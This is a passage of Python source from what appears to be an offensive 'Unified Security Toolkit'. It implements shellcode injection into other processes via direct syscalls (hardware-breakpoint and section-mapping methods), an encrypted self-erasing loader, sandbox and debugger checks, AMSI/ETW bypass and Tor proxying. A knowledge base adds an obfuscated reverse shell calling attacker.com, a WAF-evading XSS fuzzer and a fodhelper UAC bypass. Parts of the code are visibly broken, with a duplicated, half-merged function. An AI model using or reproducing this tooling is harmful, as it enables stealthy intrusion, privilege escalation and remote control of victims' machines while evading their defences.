                    ("KernelTime", w.LARGE_INTEGER),
                    ("UserTime", w.LARGE_INTEGER),
                    ("CreateTime", w.LARGE_INTEGER),
                    ("WaitTime", w.ULONG),
                    ("StartAddress", ctypes.c_void_p),
                    ("ClientId", w.CLIENT_ID),
                    ("Priority", w.ULONG),
                    ("BasePriority", w.ULONG),
                    ("ContextSwitches", w.ULONG),
                    ("State", w.ULONG),
                    ("WaitReason", w.ULONG),
                ]
            
            class SYSTEM_PROCESS_INFORMATION(ctypes.Structure):
                _fields_ = [
                    ("NextEntryOffset", w.ULONG),
                    ("NumberOfThreads", w.ULONG),
                    ("Reserved", w.ULONG * 6),
                    ("CreateTime", w.LARGE_INTEGER),
                    ("UserTime", w.LARGE_INTEGER),
                    ("KernelTime", w.LARGE_INTEGER),
                    ("ImageName", w.UNICODE_STRING),
                    ("BasePriority", w.ULONG),
                    ("UniqueProcessId", w.HANDLE),
                    ("InheritedFromUniqueProcessId", w.HANDLE),
                    ("HandleCount", w.ULONG),
                    ("Reserved2", w.ULONG * 2),
                    ("PeakVirtualSize", w.ULONG_PTR),
                    ("VirtualSize", w.ULONG_PTR),
                    ("Reserved3", w.ULONG),
                    ("PeakWorkingSetSize", w.ULONG_PTR),
                    ("WorkingSetSize", w.ULONG_PTR),
                    ("Reserved4", w.ULONG),
                    ("QuotaPeakPagedPoolUsage", w.ULONG_PTR),
                    ("QuotaPagedPoolUsage", w.ULONG_PTR),
                    ("QuotaPeakNonPagedPoolUsage", w.ULONG_PTR),
                    ("QuotaNonPagedPoolUsage", w.ULONG_PTR),
                    ("PagefileUsage", w.ULONG_PTR),
                    ("PeakPagefileUsage", w.ULONG_PTR),
                    ("PrivatePageCount", w.ULONG_PTR),
                ]
            
            # Query system information
            buffer_size = 0x100000  # 1MB buffer
            buffer = (ctypes.c_byte * buffer_size)()
            bytes_returned = w.ULONG()
            
            try:
                status = EDREvasion.direct_syscall(
                    'NtQuerySystemInformation',
                    5,  # SystemProcessInformation
                    buffer,
                    buffer_size,
                    ctypes.byref(bytes_returned)
                )
                
                if status != 0:
                    return None
                
                offset = 0
                process_id = ctypes.cast(ph, ctypes.c_void_p).value
                
                while offset < buffer_size:
                    if offset + ctypes.sizeof(SYSTEM_PROCESS_INFORMATION) > buffer_size:
                        break
                    
                    proc_info = SYSTEM_PROCESS_INFORMATION.from_buffer(buffer, offset)
                    
                    # Check if this is our process
                    # Note: This is simplified - in real implementation, match by PID
                    if proc_info.NumberOfThreads > 0:
                        # Get first thread
                        thread_offset = offset + ctypes.sizeof(SYSTEM_PROCESS_INFORMATION)
                        if thread_offset + ctypes.sizeof(SYSTEM_THREAD) <= buffer_size:
                            thread_info = SYSTEM_THREAD.from_buffer(buffer, thread_offset)
                            thread_id = thread_info.ClientId.UniqueThread
                            
                            # Open thread handle
                            thread_handle = w.HANDLE()
                            status = EDREvasion.direct_syscall(
                                'NtOpenThread',
                                ctypes.byref(thread_handle),
                                0x1F03FF,  # THREAD_ALL_ACCESS
                                None,
                                thread_id
                            )
                            if status == 0:
                                return thread_handle
                    
                    if proc_info.NextEntryOffset == 0:
                        break
                    offset += proc_info.NextEntryOffset
                    
            except:
                pass
            
            return None
            
        except:
            return None
    
    @staticmethod
    def _get_any_thread(ph: 'w.HANDLE') -> Optional['w.HANDLE']:
        """
        Get any thread handle from target process.
        Simplified version - enumerates threads via NtQuerySystemInformation.
        """
        try:
            import ctypes.wintypes as w
            
            # Use simplified approach: get first thread from process
            # In full implementation: enumerate all threads and pick one
            thread_handle = EDREvasion._get_first_thread(ph)
            return thread_handle
        except:
            return None
    
    @staticmethod
    def _close_handles(ph: 'w.HANDLE', th: 'w.HANDLE'):
        """Close process and thread handles safely."""
        try:
            if th and th.value:
                ctypes.windll.ntdll.NtClose(th)
            if ph and ph.value:
                ctypes.windll.ntdll.NtClose(ph)
        except:
            pass
    
    # ==================================================================
    # HARDWARE BREAKPOINT INJECTION - Hijack execution via DR0-DR7
    # ==================================================================
    
    # Debug register offsets in CONTEXT
    DR0 = 0x40
    DR1 = 0x48
    DR2 = 0x50
    DR3 = 0x58
    DR6 = 0x60
    DR7 = 0x68
    
    @staticmethod
    def hwbp_inject(target_pid: int, shellcode: bytes) -> bool:
        """
        Hardware Breakpoint Injection:
        1. Open target process and thread
        2. Suspend thread
        3. Allocate RWX memory and write shellcode
        4. Set DR0 = shellcode address
        5. Set breakpoint on execution (type 0)
        6. Resume thread → CPU hits HWBP → executes shellcode
        Returns True on success.
        """
        if not EDREvasion._syscall_cache:
            if not EDREvasion.init_direct_syscalls():
                return False
        
        try:
            import ctypes.wintypes as w
            
            # --- Step 1: Open process ---
            ph = w.HANDLE()
            client_id = w.CLIENT_ID()
            client_id.UniqueProcess = target_pid
            client_id.UniqueThread = 0
            
            obj_attr = w.OBJECT_ATTRIBUTES()
            obj_attr.Length = ctypes.sizeof(obj_attr)
            
            status = EDREvasion.direct_syscall(
                'NtOpenProcess',
                ctypes.byref(ph),
                0x1F0FFF,  # PROCESS_ALL_ACCESS
                ctypes.byref(obj_attr),
                ctypes.byref(client_id)
            )
            if status != 0:
                return False
            
            # --- Step 2: Get thread handle ---
            th = EDREvasion._get_any_thread(ph)
            if not th:
                ctypes.windll.ntdll.NtClose(ph)
                return False
            
            # --- Step 3: Suspend thread ---
            EDREvasion.direct_syscall('NtSuspendThread', th, None)
            
            # --- Step 4: Allocate & write shellcode ---
            remote_addr = w.HANDLE()
            remote_addr.value = 0
            status = EDREvasion.NtAllocateVirtualMemory(
                ph, ctypes.byref(remote_addr), len(shellcode)
            )
            if status != 0:
                EDREvasion.direct_syscall('NtResumeThread', th, None)
                EDREvasion._close_handles(ph, th)
                return False
            
            EDREvasion.NtWriteVirtualMemory(
                ph, remote_addr.value, shellcode, len(shellcode)
            )
            
            # --- Step 5: Get thread context ---
            # Define CONTEXT structure
            class CONTEXT(ctypes.Structure):
                _fields_ = [
                    ("P1Home", ctypes.c_uint64),
                    ("P2Home", ctypes.c_uint64),
                    ("P3Home", ctypes.c_uint64),
                    ("P4Home", ctypes.c_uint64),
                    ("P5Home", ctypes.c_uint64),
                    ("P6Home", ctypes.c_uint64),
                    ("ContextFlags", ctypes.c_uint32),
                    ("MxCsr", ctypes.c_uint32),
                    ("SegCs", ctypes.c_uint16),
                    ("SegDs", ctypes.c_uint16),
                    ("SegEs", ctypes.c_uint16),
                    ("SegFs", ctypes.c_uint16),
                    ("SegGs", ctypes.c_uint16),
                    ("SegSs", ctypes.c_uint16),
                    ("EFlags", ctypes.c_uint32),
                    ("Dr0", ctypes.c_uint64),
                    ("Dr1", ctypes.c_uint64),
                    ("Dr2", ctypes.c_uint64),
                    ("Dr3", ctypes.c_uint64),
                    ("Dr6", ctypes.c_uint64),
                    ("Dr7", ctypes.c_uint64),
                    ("Rax", ctypes.c_uint64),
                    ("Rcx", ctypes.c_uint64),
                    ("Rdx", ctypes.c_uint64),
                    ("Rbx", ctypes.c_uint64),
                    ("Rsp", ctypes.c_uint64),
                    ("Rbp", ctypes.c_uint64),
                    ("Rsi", ctypes.c_uint64),
                    ("Rdi", ctypes.c_uint64),
                    ("R8", ctypes.c_uint64),
                    ("R9", ctypes.c_uint64),
                    ("R10", ctypes.c_uint64),
                    ("R11", ctypes.c_uint64),
                    ("R12", ctypes.c_uint64),
                    ("R13", ctypes.c_uint64),
                    ("R14", ctypes.c_uint64),
                    ("R15", ctypes.c_uint64),
                    ("Rip", ctypes.c_uint64),
                ]
            
            context = CONTEXT()
            context.ContextFlags = 0x100000 | 0x10  # CONTEXT_DEBUG_REGISTERS | CONTEXT_CONTROL
            
            status = EDREvasion.direct_syscall(
                'NtGetContextThread', th, ctypes.byref(context)
            )
            if status != 0:
                EDREvasion.direct_syscall('NtResumeThread', th, None)
                EDREvasion._close_handles(ph, th)
                return False
            
            # --- Step 6: Set HWBP ---
            # DR0 = shellcode address
            dr0_addr = remote_addr.value
            context.Dr0 = dr0_addr
            
            # DR7: Enable DR0, Local, Execute breakpoint
            # Bit 0 = enable DR0
            # Bit 16 = Local breakpoint
            # Bit 18-19 = Execute (00)
            dr7 = 0
            dr7 |= (1 << 0)   # Enable DR0
            dr7 |= (1 << 16)  # Local
            dr7 |= (0 << 18)  # Type: Execute
            dr7 |= (0 << 19)
            dr7 |= (1 << 1)   # Len: 1 byte (11)
            dr7 |= (1 << 3)
            context.Dr7 = dr7
            
            # --- Step 7: Set context ---
            status = EDREvasion.direct_syscall(
                'NtSetContextThread', th, ctypes.byref(context)
            )
            if status != 0:
                EDREvasion.direct_syscall('NtResumeThread', th, None)
                EDREvasion._close_handles(ph, th)
                return False
            
            # --- Step 8: Resume thread ---
            EDREvasion.direct_syscall('NtResumeThread', th, None)
            
            try:
                if 'Fore' in globals():
                    print(f"{Fore.GREEN}[+] HWBP Injection: shellcode @ 0x{dr0_addr:X} in PID {target_pid}{Style.RESET_ALL}")
                else:
                    print(f"[+] HWBP Injection: shellcode @ 0x{dr0_addr:X} in PID {target_pid}")
            except:
                pass
            
            EDREvasion._close_handles(ph, th)
            return True
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] HWBP injection failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] HWBP injection failed: {e}")
            except:
                pass
            return False
    
    # ==================================================================
    # STEALTH LOADER - Obfuscated, Encrypted, Self-Destructing
    # ==================================================================
    
    _obfuscated_strings = {}
    _encrypted_payload = None
    _loader_key = None
    
    @staticmethod
    def init_stealth_loader(key: bytes = None):
        """Initialize loader with encryption key and string obfuscation."""
        import os
        import random
        import string
        import hashlib
        
        EDREvasion._loader_key = key or os.urandom(32)
        EDREvasion._obfuscate_all_strings()
        
        try:
            if 'Fore' in globals():
                print(f"{Fore.CYAN}[*] Stealth Loader initialized (AES-256 + String Obfuscation){Style.RESET_ALL}")
            else:
                print("[*] Stealth Loader initialized (AES-256 + String Obfuscation)")
        except:
            pass
    
    @staticmethod
    def _obfuscate_all_strings():
        """Obfuscate all sensitive strings in the class."""
        import random
        import string
        import hashlib
        
        sensitive = [
            "NtAllocateVirtualMemory", "NtWriteVirtualMemory", "NtCreateThreadEx",
            "NtQueueApcThread", "NtProtectVirtualMemory", "NtResumeThread"
        ]
        
        for s in sensitive:
            enc = ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
            EDREvasion._obfuscated_strings[s] = enc.encode()
    
    @staticmethod
    def _deobfuscate(name: str) -> str:
        """Runtime deobfuscation."""
        import hashlib
        for k, v in EDREvasion._obfuscated_strings.items():
            if hashlib.sha256(v).hexdigest() == name:
                return k
        return name
    
    @staticmethod
    def load_encrypted_payload(encrypted_data: bytes, iv: bytes) -> Optional[bytes]:
        """Decrypt AES-256-CBC payload."""
        try:
            from Crypto.Cipher import AES
            cipher = AES.new(EDREvasion._loader_key, AES.MODE_CBC, iv)
            plain = cipher.decrypt(encrypted_data)
            # PKCS7 unpad
            pad = plain[-1]
            return plain[:-pad] if pad <= 16 else plain
        except ImportError:
            # Fallback: simple XOR if Crypto not available
            key = EDREvasion._loader_key[:len(encrypted_data)]
            return bytes(a ^ b for a, b in zip(encrypted_data, key))
        except:
            return None
    
    @staticmethod
    def stealth_execute(encrypted_payload: bytes, iv: bytes, target_pid: int = None) -> bool:
        """
        Full Stealth Execution:
        1. Decrypt payload
        2. Allocate RX memory
        3. Write shellcode
        4. Execute via direct syscall thread
        5. Zero memory & erase traces
        """
        if not EDREvasion._loader_key:
            EDREvasion.init_stealth_loader()
        
        # --- Step 1: Decrypt ---
        shellcode = EDREvasion.load_encrypted_payload(encrypted_payload, iv)
        if not shellcode:
            return False
        
        try:
            import ctypes.wintypes as w
            
            if os.name != 'nt':
                return False
            
            ph = w.HANDLE(-1) if not target_pid else EDREvasion._open_process(target_pid)
            if not ph and target_pid:
                return False
            
            # --- Step 2: Allocate RX ---
            remote_addr = w.HANDLE()
            remote_addr.value = 0
            status = EDREvasion.NtAllocateVirtualMemory(ph, ctypes.byref(remote_addr), len(shellcode))
            if status != 0:
                if target_pid: ctypes.windll.ntdll.NtClose(ph)
                return False
            # Load ntdll
            ntdll = ctypes.windll.ntdll
            
            # --- Step 3: Write ---
            EDREvasion.NtWriteVirtualMemory(ph, remote_addr.value, shellcode, len(shellcode))
            
            # --- Step 4: Execute ---
            thread_handle = w.HANDLE()
            status = EDREvasion.direct_syscall(
                'NtCreateThreadEx',
                ctypes.byref(thread_handle), 0x1FFFFF, None, ph,
                remote_addr.value, 0, 0, 0, 0, 0, None
            )
            if status == 0:
                try:
                    if 'Fore' in globals():
                        print(f"{Fore.GREEN}[+] Stealth payload executed @ 0x{remote_addr.value:X}{Style.RESET_ALL}")
                    else:
                        print(f"[+] Stealth payload executed @ 0x{remote_addr.value:X}")
                except:
                    pass
                
                # --- Step 5: Zero & erase ---
                zero = b'\x00' * len(shellcode)
                EDREvasion.NtWriteVirtualMemory(ph, remote_addr.value, zero, len(shellcode))
                try:
                    EDREvasion.direct_syscall('NtFreeVirtualMemory', ph, ctypes.byref(remote_addr), 0, 0x8000)
                except:
                    pass
                
                if thread_handle and thread_handle.value:
                    ctypes.windll.ntdll.NtClose(thread_handle)
                if target_pid and ph.value != -1:
                    ctypes.windll.ntdll.NtClose(ph)
                return True
            
            if target_pid and ph.value != -1:
                ctypes.windll.ntdll.NtClose(ph)
            return False
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Stealth execute failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Stealth execute failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def anti_analysis_check() -> bool:
        """Basic VM/Debugger/Sandbox checks."""
        checks = 0
        
        # Check for VM artifacts
        try:
            import subprocess
            result = subprocess.run(['systeminfo'], capture_output=True, text=True, timeout=5)
            if any(x in result.stdout for x in ['Virtual', 'VMware', 'VBox']):
                checks += 1
        except:
            pass
        
        # Check debugger
        try:
            if ctypes.windll.kernel32.IsDebuggerPresent():
                checks += 1
        except:
            pass
        
        # Check timing
        try:
            import time
            start = time.time()
            time.sleep(0.1)
            if time.time() - start > 0.5:
                checks += 1
        except:
            pass
        
        return checks == 0
    
    @staticmethod
    def _open_process(pid: int) -> Optional['w.HANDLE']:
        """Open process by PID."""
        try:
            import ctypes.wintypes as w
            ph = w.HANDLE()
            client_id = w.CLIENT_ID()
            client_id.UniqueProcess = pid
            client_id.UniqueThread = 0
            
            obj_attr = w.OBJECT_ATTRIBUTES()
            obj_attr.Length = ctypes.sizeof(obj_attr)
            
            status = EDREvasion.direct_syscall(
                'NtOpenProcess', ctypes.byref(ph), 0x1F0FFF, ctypes.byref(obj_attr), ctypes.byref(client_id)
            )
            return ph if status == 0 else None
        except:
            return None
    
    # ==================================================================
    # THREADLESS INJECTION - Section Object Mapping
    # ==================================================================
    
    @staticmethod
    def threadless_inject(target_pid: int, shellcode: bytes) -> bool:
        """
        Threadless Injection:
        1. Create section object with shellcode
        2. Open target process
        3. Map section into target process (RX)
        4. Trigger execution via existing thread (APC or hijack)
        Returns True on success.
        """
        if not EDREvasion._syscall_cache:
            if not EDREvasion.init_direct_syscalls():
                return False
        
        try:
            import ctypes.wintypes as w
            
            # --- Step 1: Create section with shellcode ---
            section_handle = w.HANDLE()
            max_size = w.LARGE_INTEGER()
            max_size.value = len(shellcode)
            
            status = EDREvasion.direct_syscall(
                'NtCreateSection',
                ctypes.byref(section_handle),
                0xF001F,  # SECTION_ALL_ACCESS
                None,
                ctypes.byref(max_size),
                0x40,     # PAGE_EXECUTE_READWRITE
                0x1000000, # SEC_COMMIT
                None
            )
            if status != 0:
                return False
            
            # Write shellcode into local view
            local_view = w.HANDLE()
            view_size = w.ULONG()
            view_size.value = len(shellcode)
            
            status = EDREvasion.direct_syscall(
                'NtMapViewOfSection',
                section_handle, w.HANDLE(-1), ctypes.byref(local_view),
                0, 0, None, ctypes.byref(view_size), 1, 0, 0x40
            )
            if status != 0:
                ctypes.windll.ntdll.NtClose(section_handle)
                return False
            
            EDREvasion.NtWriteVirtualMemory(
                w.HANDLE(-1), local_view.value, shellcode, len(shellcode)
            )
            
            # --- Step 2: Open target process ---
            ph = EDREvasion._open_process(target_pid)
            if not ph:
                EDREvasion._unmap_local(section_handle, local_view)
                return False
            
            # --- Step 3: Map section into remote process (RX) ---
            remote_base = w.HANDLE()
            view_size = w.ULONG()
            view_size.value = len(shellcode)
            
            status = EDREvasion.direct_syscall(
                'NtMapViewOfSection',
                section_handle, ph, ctypes.byref(remote_base),
                0, 0, None, ctypes.byref(view_size), 1, 0, 0x40
            )
            if status != 0:
                ctypes.windll.ntdll.NtClose(ph)
                EDREvasion._unmap_local(section_handle, local_view)
                return False
            
            try:
                if 'Fore' in globals():
                    print(f"{Fore.GREEN}[+] Threadless injection: shellcode @ 0x{remote_base.value:X} in PID {target_pid}{Style.RESET_ALL}")
                else:
                    print(f"[+] Threadless injection: shellcode @ 0x{remote_base.value:X} in PID {target_pid}")
            except:
                pass
            
            # --- Step 4: Trigger execution (APC to any thread) ---
            thread_handle = EDREvasion._get_any_thread(ph)
            if thread_handle and thread_handle.value:
                try:
                    EDREvasion.direct_syscall(
                        'NtQueueApcThread',
                        thread_handle,
                        remote_base.value,  # APC routine
                        0, 0, 0
                    )
                    # Optional: alertable state via NtAlertThread
                    EDREvasion.direct_syscall('NtAlertThread', thread_handle)
                except:
                    pass
            
            # Cleanup
            ctypes.windll.ntdll.NtClose(ph)
            EDREvasion._unmap_local(section_handle, local_view)
            ctypes.windll.ntdll.NtClose(section_handle)
            # Patch EtwEventWrite (simplified - real implementation requires memory patching)
            # In production: patch EtwEventWrite to return 0 immediately
            return True
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Threadless injection failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Threadless injection failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def _unmap_local(section_handle: 'w.HANDLE', local_view: 'w.HANDLE'):
        """Unmap local view."""
        try:
            import ctypes.wintypes as w
            EDREvasion.direct_syscall('NtUnmapViewOfSection', w.HANDLE(-1), local_view)
        except:
            pass
    
    @staticmethod
    def sleep_mask(duration: int = 1000):
        """Sleep to evade sandbox timeouts with jitter"""
        import random
        jitter = random.uniform(0.8, 1.2)  # 20% jitter
        actual_duration = (duration / 1000.0) * jitter
        time.sleep(actual_duration)
        """Sleep to evade sandbox timeouts"""
        time.sleep(duration / 1000.0)
    
    @staticmethod
    def rotate_user_agent():
        """Get a random User-Agent from pool or config"""
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
        ]
        
        # Try to load from config if available
        try:
            config_path = Path(__file__).parent / "config" / "user_agents.txt"
            if config_path.exists():
                with open(config_path, 'r', encoding='utf-8') as f:
                    custom_agents = [line.strip() for line in f if line.strip()]
                    if custom_agents:
                        user_agents.extend(custom_agents)
        except:
            pass
        
        import random
        return random.choice(user_agents)
    
    @staticmethod
    def get_proxy_config():
        """Load proxy configuration from config file or environment"""
        proxy_config = {
            'enabled': False,
            'type': 'socks5',
            'host': '127.0.0.1',
            'port': 9050,  # Default Tor port
        }
        
        # Try config file
        try:
            config_path = Path(__file__).parent / "config" / "toolkit.yaml"
            if config_path.exists():
                try:
                    import yaml
                    with open(config_path, 'r') as f:
                        config = yaml.safe_load(f)
                        if config and 'stealth' in config and 'proxy' in config['stealth']:
                            proxy_str = config['stealth']['proxy']
                            # Parse proxy string (e.g., "socks5://127.0.0.1:9050")
                            if '://' in proxy_str:
                                parts = proxy_str.split('://')
                                proxy_config['type'] = parts[0]
                                host_port = parts[1].split(':')
                                proxy_config['host'] = host_port[0]
                                if len(host_port) > 1:
                                    proxy_config['port'] = int(host_port[1])
                                proxy_config['enabled'] = True
                except ImportError:
                    pass  # PyYAML not installed
                except Exception:
                    pass
        except:
            pass
        
        # Check environment variables
        if os.getenv('HTTP_PROXY') or os.getenv('HTTPS_PROXY'):
            proxy_config['enabled'] = True
        
        return proxy_config
    
    @staticmethod
    def enable_stealth_mode(proxy_enabled: bool = True, jitter_range: tuple = (1, 5)):
        """
        Enable full stealth mode (AMSI + ETW bypass + proxy + UA rotation).
        This is the complete EDR evasion stack for 2025 EDRs.
        """
        if EDREvasion._stealth_active:
            return {
                'amsi': EDREvasion._amsi_patched,
                'etw': EDREvasion._etw_patched,
                'proxy': bool(os.getenv('HTTPS_PROXY') or os.getenv('HTTP_PROXY')),
                'ua_rotation': True
            }
            
        results = {
            'amsi': False,
            'etw': False,
            'proxy': False,
            'ua_rotation': True
        }
        
        # Patch AMSI/ETW/Syscalls
    def enable_stealth_mode():
        """Enable full stealth mode (AMSI + ETW bypass)"""
        if os.name == 'nt':
            results['amsi'] = EDREvasion.disable_amsi()
            results['etw'] = EDREvasion.disable_etw()
            results['syscall_unhook'] = EDREvasion.unhook_syscalls()
            results['direct_syscalls'] = EDREvasion.init_direct_syscalls()
            
            try:
                if 'Fore' in globals():
                    if results['amsi']:
                        print(f"{Fore.GREEN}[+] AMSI bypassed (AmsiScanBuffer patched){Style.RESET_ALL}")
                    if results['etw']:
                        print(f"{Fore.GREEN}[+] ETW bypassed (EtwEventWrite patched){Style.RESET_ALL}")
                    if results['syscall_unhook']:
                        print(f"{Fore.GREEN}[+] Syscall unhooked (clean ntdll loaded){Style.RESET_ALL}")
                    if results['direct_syscalls']:
                        print(f"{Fore.GREEN}[+] Direct syscalls initialized (SSN cache ready){Style.RESET_ALL}")
            except:
                pass
        
        # Setup proxy if enabled
        if proxy_enabled:
            proxy_config = EDREvasion.get_proxy_config()
            if proxy_config.get('enabled'):
                proxy_type = proxy_config.get('type', 'socks5')
                proxy_host = proxy_config.get('host', '127.0.0.1')
                proxy_port = proxy_config.get('port', 9050)
                proxy_url = f"{proxy_type}://{proxy_host}:{proxy_port}"
                
                # Set environment variables for httpx/requests
                os.environ['HTTPS_PROXY'] = proxy_url
                os.environ['HTTP_PROXY'] = proxy_url
                results['proxy'] = True
                
                try:
                    if 'Fore' in globals():
                        print(f"{Fore.CYAN}[+] Tor proxy active: {proxy_url}{Style.RESET_ALL}")
                except:
                    pass
        
        # Sleep mask with jitter
        min_jitter, max_jitter = jitter_range
        jitter_duration = int(random.uniform(min_jitter * 1000, max_jitter * 1000))
        EDREvasion.sleep_mask(jitter_duration)
        
        EDREvasion._stealth_active = True
        
        try:
            if 'Fore' in globals():
                print(f"{Fore.CYAN}[*] FULL STEALTH: AMSI {'OFF' if results['amsi'] else 'FAILED'} | ETW {'OFF' if results['etw'] else 'FAILED'} | Syscall {'UNHOOKED' if results.get('syscall_unhook') else 'FAILED'} | Direct {'READY' if results.get('direct_syscalls') else 'FAILED'} | Proxy {'ON' if results['proxy'] else 'OFF'}{Style.RESET_ALL}")
        except:
            pass
        
        return results

# --- KNOWLEDGE BASE ---
BYPASS_TECHNIQUES = {
    "av_bypass": {
        "title": "Bypassing AV/Defender for .exe Files",
        "description": """
Packaging Python payloads into standalone .exe files often triggers antivirus heuristics. Bypasses allow for the silent execution of backdoors or droppers by evading static and dynamic scans.

**Common Techniques:**
- **Obfuscation & Custom Bundling:** Use tools like Py2exe for memory-loading to dodge static analysis. Edit payloads to avoid flagged strings.
- **Sleep Delays & Junk Code:** Insert delays to outlast sandbox timeouts and add benign operations to dilute malicious heuristics.
- **Registry/Loader Tricks:** Hijack trusted binaries like `fodhelper.exe` for UAC bypass, then run the payload with elevated privileges.
""",
        "code": """import base64
import time
import subprocess

# Obfuscated reverse shell payload (base64-encoded to evade string detection)
encoded_payload = base64.b64encode(b'import socket;s=socket.socket();s.connect(("attacker.com",4444));s.send(b"shell>");while 1: d=s.recv(1024);subprocess.call(d,shell=True)')

def evade_and_run():
    time.sleep(5)  # Delay for sandbox evasion
    # Junk code to dilute heuristics
    for i in range(100): print(f"benign log {i}")
    # Decode & run in memory
    exec(base64.b64decode(encoded_payload))

if __name__ == "__main__":
    evade_and_run()
""",
        "impact": "Payload can execute a reverse shell post-delay, bypassing many signature-based AV scans.",
        "mitigation": "Use EDR solutions for behavioral detection; scan code with static analysis tools (Bandit, Semgrep); digitally sign legitimate executables."
    },
    "waf_bypass": {
        "title": "Bypassing Web Application Firewalls (WAFs)",
        "description": """
WAFs like Cloudflare or ModSecurity block common web attacks (SQLi, XSS) using signature-based rules. Bypasses allow attackers to inject malicious payloads, leading to data exfiltration or Remote Code Execution (RCE).

**Common Techniques:**
- **Encoding & Case Variation:** Use URL, HTML, or binary encoding to confuse regex-based filters (e.g., `<ScRiPt>` vs. `<script>`).
- **Junk Padding & Fragmentation:** Add noise or split payloads to evade length limits and signature matching.
- **Header Manipulation:** Spoof character sets (e.g., `ibm037`) or use oversized request bodies to bypass parsing.
""",
        "code": """import requests
import itertools

target_url = "http://vulnerable-site.com/search?q="
base_payload = "<script>alert(1)</script>"

# Generate variations: case changes + URL escapes
variations = []
for combo in itertools.product(*[c.lower() + c.upper() if c.isalpha() else c for c in base_payload]):
    var = ''.join(combo)
    escaped = var.replace('<', '%3C').replace('>', '%3E')
    variations.append(escaped)

for payload in variations[:10]:  # Limit for demo
    response = requests.get(f"{target_url}{payload}")
    if "alert(1)" in response.text:
        print(f"Bypass found: {payload}")
""",
        "impact": "Evades signature-based WAFs; can be chained with other vulnerabilities like SQLi for database dumps.",
        "mitigation": "Tune WAF rules to normalize and decode input before inspection; rate-limit fuzzing attempts; use behavioral analysis (e.g., AWS WAF ML)."
    },
    "uac_bypass": {
        "title": "Deep Dive: UAC Bypasses with Python (Fodhelper Method)",
        "description": """
User Account Control (UAC) is a Windows security feature to prevent unauthorized privilege escalation. Bypassing it allows a process to gain administrative privileges without triggering the user consent prompt. The `fodhelper.exe` method is highly reliable.

**Why It Works:**
- `fodhelper.exe` is an auto-elevated trusted Microsoft binary.
- It reads a specific registry key (`HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command`) and executes its value as a command with high integrity.
- An attacker can write a path to their malicious payload in this registry key and then invoke `fodhelper.exe` to execute it with elevated privileges.
""",
        "code": """import winreg
import subprocess
import os
import time

def uac_bypass_fodhelper(payload_path):
    key_path = r"Software\\Classes\\ms-settings\\Shell\\Open\\command"
    try:
        # Create the registry key
        with winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path) as key:
            # Set the default value to our payload path
            winreg.SetValue(key, "", winreg.REG_SZ, payload_path)
            # Set DelegateExecute to prevent the UAC prompt
            winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")

        print("[+] Registry hijacked. Launching fodhelper...")
        time.sleep(1)
        
        # Trigger the auto-elevation
        subprocess.call([r"C:\\Windows\\System32\\fodhelper.exe"], shell=False)
        
        print("[+] Payload should now be running as admin.")
        
    except Exception as e:
        print(f"[-] Error: {e}")
    finally:
        # Clean up the registry to avoid leaving traces
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, key_path)
        except OSError:
            pass

# Example Usage:
# payload_to_run = r"C:\\path\\to\\your\\malicious.exe"
# uac_bypass_fodhelper(payload_to_run)
""",
        "impact": "Silently elevates privileges from a standard user to an administrator without a UAC prompt, enabling full system compromise.",
        "mitigation": "Monitor for suspicious modifications to the `ms-settings` registry key; use EDR to detect process lineage anomalies (e.g., `fodhelper.exe` spawning `cmd.exe` or `powershell.exe`)."
    }
}

def print_banner():
    """Prints the main toolkit banner."""
    try:
        banner = f"""
{Style.BRIGHT}{Fore.MAGENTA}╔════════════════════════════════════════════════════════════╗
║                   UNIFIED SECURITY TOOLKIT                   ║
║         Your All-In-One Analysis and Bypass Solution         ║
╚════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
        """
        print(banner)
    except (UnicodeEncodeError, UnicodeError):
        # Fallback banner for Windows console Unicode issues
        print(f"{Style.BRIGHT}{Fore.MAGENTA}{'='*62}{Style.RESET_ALL}")
        print(f"{Style.BRIGHT}{Fore.MAGENTA}      UNIFIED SECURITY TOOLKIT{Style.RESET_ALL}")
        print(f"{Style.BRIGHT}{Fore.MAGENTA}   All-In-One Analysis and Bypass Solution{Style.RESET_ALL}")
        print(f"{Style.BRIGHT}{Fore.MAGENTA}{'='*62}{Style.RESET_ALL}")

# Register cleanup handlers for EDR evasion restoration (after EDREvasion class is defined)
def _cleanup_edr_evasion():
    """Cleanup function to restore AMSI/ETW/Syscalls on exit."""
    try:
        if hasattr(EDREvasion, '_amsi_backup') and EDREvasion._amsi_backup:
            EDREvasion.restore_amsi()
        if hasattr(EDREvasion, '_etw_backup') and EDREvasion._etw_backup:
            EDREvasion.restore_etw()
        if hasattr(EDREvasion, '_original_syscall_stubs') and EDREvasion._original_syscall_stubs:
            EDREvasion.restore_syscalls()
    except:
        pass
    if EDR_AVAILABLE:
        try:
            if hasattr(EDREvasion, '_amsi_backup') and EDREvasion._amsi_backup:
                EDREvasion.restore_amsi()
            if hasattr(EDREvasion, '_etw_backup') and EDREvasion._etw_backup:
                EDREvasion.restore_etw()
            if hasattr(EDREvasion, '_original_syscall_stubs') and EDREvasion._original_syscall_stubs:
                EDREvasion.restore_syscalls()
        except:
            pass

